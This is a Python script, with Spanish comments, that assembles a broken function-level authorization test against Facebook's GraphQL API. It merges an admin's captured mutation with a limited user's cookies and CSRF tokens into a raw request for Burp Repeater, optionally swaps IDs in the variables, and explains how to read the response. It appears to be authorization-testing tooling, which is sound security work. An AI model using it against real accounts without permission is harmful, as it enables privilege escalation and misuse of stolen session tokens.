#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Construye una petición BFLA de prueba combinando:
  - La MUTACIÓN capturada del admin (doc_id, variables, friendly_name)
  - La SESIÓN del usuario limitado (cookies, fb_dtsg de una petición cualquiera)

Genera un archivo listo para pegar en Burp Repeater.

Uso:
    python construir-bfla.py --mutacion admin-captura.txt --sesion limitado-captura.txt --salida test-bfla.txt

    --mutacion : petición cruda de la acción sensible (hecha por el admin)
    --sesion   : cualquier petición cruda del usuario limitado (para extraer cookies+fb_dtsg)
    --salida   : archivo de salida con la petición híbrida

Lo que hace:
    1. De --mutacion toma: doc_id, fb_api_req_friendly_name, variables
    2. De --sesion toma: Cookie header, fb_dtsg, jazoest, __user (c_user)
    3. Mezcla ambos en una petición POST /api/graphql/ lista para Repeater
"""
import sys
import re
import json
import argparse
from urllib.parse import unquote, quote


def extraer_headers_body(texto: str):
    for sep in ("\r\n\r\n", "\n\n"):
        if sep in texto:
            h, b = texto.split(sep, 1)
            return h, b
    return "", texto


def extraer_cookie(headers: str) -> str:
    for linea in headers.splitlines():
        if linea.lower().startswith("cookie:"):
            return linea.split(":", 1)[1].strip()
    return ""


def extraer_host(headers: str) -> str:
    for linea in headers.splitlines():
        if linea.lower().startswith("host:"):
            return linea.split(":", 1)[1].strip()
    return "www.facebook.com"


def parsear_body(body: str) -> dict:
    body = body.strip()
    if body.startswith("{"):
        try:
            return json.loads(body)
        except json.JSONDecodeError:
            pass
    params = {}
    for par in body.split("&"):
        if "=" not in par:
            continue
        k, v = par.split("=", 1)
        params[unquote(k)] = unquote(v)
    return params


def main():
    parser = argparse.ArgumentParser(description="Construye petición BFLA para Burp Repeater")
    parser.add_argument("--mutacion", required=True, help="Petición cruda del admin (acción sensible)")
    parser.add_argument("--sesion", required=True, help="Petición cruda del usuario limitado (cualquiera)")
    parser.add_argument("--salida", default="test-bfla.txt", help="Archivo de salida")
    parser.add_argument("--swap-ids", nargs="*", help="Pares clave=valor para cambiar IDs en variables (ej: admin_id=12345)")
    args = parser.parse_args()

    with open(args.mutacion, "r", encoding="utf-8", errors="replace") as f:
        txt_mut = f.read()
    with open(args.sesion, "r", encoding="utf-8", errors="replace") as f:
        txt_ses = f.read()

    h_mut, b_mut = extraer_headers_body(txt_mut)
    h_ses, b_ses = extraer_headers_body(txt_ses)

    params_mut = parsear_body(b_mut)
    params_ses = parsear_body(b_ses)

    doc_id = params_mut.get("doc_id", "???")
    friendly = params_mut.get("fb_api_req_friendly_name", "???")
    variables = params_mut.get("variables", "{}")

    # Si hay swap-ids, aplicarlos a variables
    if args.swap_ids:
        try:
            var_obj = json.loads(variables) if isinstance(variables, str) else variables
            for par in args.swap_ids:
                k, v = par.split("=", 1)
                def swap_recursivo(obj, clave, valor):
                    if isinstance(obj, dict):
                        for ok in list(obj.keys()):
                            if ok == clave:
                                obj[ok] = valor
                            else:
                                swap_recursivo(obj[ok], clave, valor)
                    elif isinstance(obj, list):
                        for item in obj:
                            swap_recursivo(item, clave, valor)
                swap_recursivo(var_obj, k, v)
            variables = json.dumps(var_obj, separators=(",", ":"))
        except (json.JSONDecodeError, ValueError) as e:
            print(f"[!] Error al modificar variables: {e}", file=sys.stderr)

    fb_dtsg = params_ses.get("fb_dtsg", "[FALTA]")
    jazoest = params_ses.get("jazoest", "")
    lsd = params_ses.get("lsd", "")
    cookie = extraer_cookie(h_ses)
    host = extraer_host(h_mut) or extraer_host(h_ses)

    # Extraer __user / c_user de la cookie o del body
    c_user = ""
    m = re.search(r"c_user=(\d+)", cookie)
    if m:
        c_user = m.group(1)
    if not c_user:
        c_user = params_ses.get("__user", "")

    # Construir body
    pares = [
        ("doc_id", doc_id),
        ("fb_api_req_friendly_name", friendly),
        ("variables", variables),
        ("fb_dtsg", fb_dtsg),
    ]
    if jazoest:
        pares.append(("jazoest", jazoest))
    if lsd:
        pares.append(("lsd", lsd))
    if c_user:
        pares.append(("__user", c_user))

    body = "&".join(f"{k}={quote(v, safe='')}" for k, v in pares)

    peticion = (
        f"POST /api/graphql/ HTTP/2\r\n"
        f"Host: {host}\r\n"
        f"Cookie: {cookie}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"User-Agent: Mozilla/5.0\r\n"
        f"\r\n"
        f"{body}"
    )

    with open(args.salida, "w", encoding="utf-8") as f:
        f.write(peticion)

    print(f"[OK] Petición BFLA escrita en: {args.salida}")
    print(f"     Mutación: {friendly} (doc_id={doc_id})")
    print(f"     Sesión de: c_user={c_user}")
    print(f"     Variables: {variables[:120]}...")
    if args.swap_ids:
        print(f"     IDs cambiados: {args.swap_ids}")
    print()
    print("INSTRUCCIONES:")
    print("  1. Abre Burp → Repeater → pega el contenido del archivo")
    print("  2. Target: https://" + host)
    print("  3. Send")
    print("  4. Lee la respuesta:")
    print('     - "permission" / "denied" / error 200 → SEGURO (rol validado)')
    print("     - Acción ejecutada / datos devueltos   → POSIBLE BUG")
    print("     - Re-auth requerida                    → Control extra activo")
    print('     - "noncoercible" / error formato       → Variables mal formateadas')


if __name__ == "__main__":
    main()
